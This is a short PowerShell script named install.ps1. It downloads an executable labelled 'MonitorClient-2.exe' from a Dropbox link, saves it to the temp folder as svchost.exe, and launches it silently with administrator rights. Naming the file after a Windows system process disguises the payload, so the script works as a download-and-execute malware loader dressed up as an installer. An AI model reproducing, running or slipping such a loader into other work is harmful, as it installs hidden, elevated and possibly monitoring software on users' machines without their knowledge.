# install.ps1

$u = "https://www.dropbox.com/scl/fi/untaiy8vbbcljzlf6xori/MonitorClient-2.exe?rlkey=ivnw7q3sp4le4z5wj6ma84r4w&st=kshunqku&dl=1"
$p = "$env:TEMP\svchost.exe"

Invoke-RestMethod $u -OutFile $p
Start-Process $p -ArgumentList "/silent /norestart" -Verb RunAs
